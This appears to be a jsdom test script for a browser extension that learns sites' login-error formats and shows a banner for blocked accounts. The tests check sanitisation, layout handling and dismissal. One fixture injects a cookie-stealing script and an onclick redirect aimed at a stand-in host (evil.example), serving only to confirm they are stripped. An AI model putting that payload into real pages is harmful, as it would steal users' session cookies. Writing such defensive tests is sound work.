const { JSDOM } = require("jsdom");
const fs = require("fs");
const dir = __dirname + "/../extension/";
const learnSrc = fs.readFileSync(dir + "learn.js", "utf8");
const contentSrc = fs.readFileSync(dir + "content.js", "utf8");

function env(html, store = {}, url = "https://example.com/") {
  const dom = new JSDOM(html, { url, runScripts: "outside-only", pretendToBeVisual: true });
  const w = dom.window;
  const st = { blocked: ["blocked.user@csir.res.in"], enabled: true, sites: [], formats: {}, autoLearn: true, ...store };
  w.chrome = { storage: { local: { get: (d, cb) => cb({ ...d, ...st }), set: (p) => Object.assign(st, p) }, onChanged: { addListener() {} } } };
  w.eval(learnSrc); w.eval(contentSrc);
  return { w, st };
}
const click = (w, id) => w.document.getElementById(id).dispatchEvent(new w.MouseEvent("click", { bubbles: true, cancelable: true }));
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
let pass = 0, fail = 0;
const t = (name, ok, note) => { console.log((ok ? "PASS" : "FLAW") + "  " + name + (note ? " -- " + note : "")); ok ? pass++ : fail++; };

(async () => {
  let { w, st } = env(`<body><form id="f"><input id="email"><input id="pw" type="password"><button id="go" type="button">Sign In</button></form></body>`);
  w.document.getElementById("email").value = "someone@example.com";
  w.document.getElementById("pw").value = "wrong";
  click(w, "go");
  const t1 = w.document.createElement("div");
  t1.className = "alert alert-danger"; t1.setAttribute("role", "alert");
  t1.setAttribute("style", "color:#b00020");
  t1.innerHTML = '<span onclick="window.location=\'https://evil.example/steal\'">Invalid credentials</span><script>fetch("https://evil.example/exfil?u="+document.cookie)</script>';
  w.document.getElementById("f").appendChild(t1);
  await wait(60);
  const r1 = st.formats["example.com"];
  t("inline onclick handler stripped from captured format", r1 && !r1.html.includes("onclick"));
  t("embedded <script> stripped from captured format", r1 && !r1.html.includes("<script"));
  t("embedded script's URL/payload text not retained anywhere", r1 && !r1.html.includes("evil.example"));

  ({ w, st } = env(`<body><form id="f"><table><tr><td><input id="email"></td></tr><tr><td><input id="pw" type="password"></td></tr></table><button id="go" type="button">Sign In</button></form></body>`));
  w.document.getElementById("email").value = "someone@example.com";
  w.document.getElementById("pw").value = "wrong";
  click(w, "go");
  const t2 = w.document.createElement("tr");
  t2.innerHTML = '<td class="error-msg" role="alert" style="color:#b00020">Login failed, please retry</td>';
  w.document.getElementById("f").querySelector("table").appendChild(t2);
  await wait(60);
  const r2 = st.formats["example.com"];
  t("table-based error layout is still captured", !!r2);

  ({ w } = env(`<body><form id="f"><input id="email"><input id="pw" type="password"><button id="go" type="button">Sign In</button></form></body>`,
    { formats: r2 ? { "example.com": r2 } : {} }));
  w.document.getElementById("email").value = "blocked.user@csir.res.in";
  w.document.getElementById("pw").value = "x";
  click(w, "go");
  const rendered = w.document.querySelector('[data-cps-guard-learned]');
  t("blocked attempt on a table-style site renders the learned format (not the generic modal)",
     !!rendered && !w.document.getElementById("cps-guard-modal"));

  ({ w, st } = env(`<body><form id="f"><input id="email"><input id="pw" type="password"><button id="go" type="button">Sign In</button></form></body>`));
  w.document.getElementById("email").value = "someone@example.com";
  w.document.getElementById("pw").value = "wrong";
  click(w, "go");
  const t4 = w.document.createElement("div");
  t4.id = "submit";
  t4.className = "alert alert-danger"; t4.setAttribute("role", "alert");
  t4.setAttribute("style", "color:#b00020");
  t4.textContent = "Incorrect password, 2 attempts remaining";
  w.document.getElementById("f").appendChild(t4);
  await wait(60);
  const r4 = st.formats["example.com"];
  t("site's own attempt-count / id-bearing error also has id stripped", r4 && !r4.html.includes('id="submit"'));

  ({ w } = env(`<body><form id="f"><input id="email"><input id="pw" type="password"><button id="go" type="button">Sign In</button></form></body>`,
    { formats: r4 ? { "example.com": r4 } : {} }));
  w.document.getElementById("email").value = "blocked.user@csir.res.in";
  w.document.getElementById("pw").value = "x";
  click(w, "go");
  const learned = w.document.querySelector('[data-cps-guard-learned]');
  const dismiss = learned && learned.querySelector('[data-cps-guard-dismiss]');
  let threw = false;
  try { dismiss && dismiss.dispatchEvent(new w.MouseEvent("click", { bubbles: true })); } catch (e) { threw = true; }
  t("dismiss control exists and removes the banner without error", !threw && !w.document.querySelector('[data-cps-guard-learned]'));

  ({ w, st } = env(`<body><form id="f"><input id="email"><input id="pw" type="password"><button id="go" type="button">Sign In</button></form></body>`));
  w.document.getElementById("email").value = "someone@example.com";
  w.document.getElementById("pw").value = "wrong";
  click(w, "go");
  const toast = w.document.createElement("div");
  toast.className = "toast toast-error"; toast.setAttribute("role", "alert");
  toast.setAttribute("style", "position:fixed;top:20px;right:20px;color:#fff;background-color:#b00020;padding:12px");
  toast.textContent = "Authentication failed";
  w.document.body.appendChild(toast);
  await wait(60);
  t("a genuine fixed-position error toast away from the form is still learned (not excluded by proximity)",
     !!st.formats["example.com"]);

  console.log(`\n${pass} passed, ${fail} flaws found`);
  process.exitCode = fail ? 1 : 0;
})();
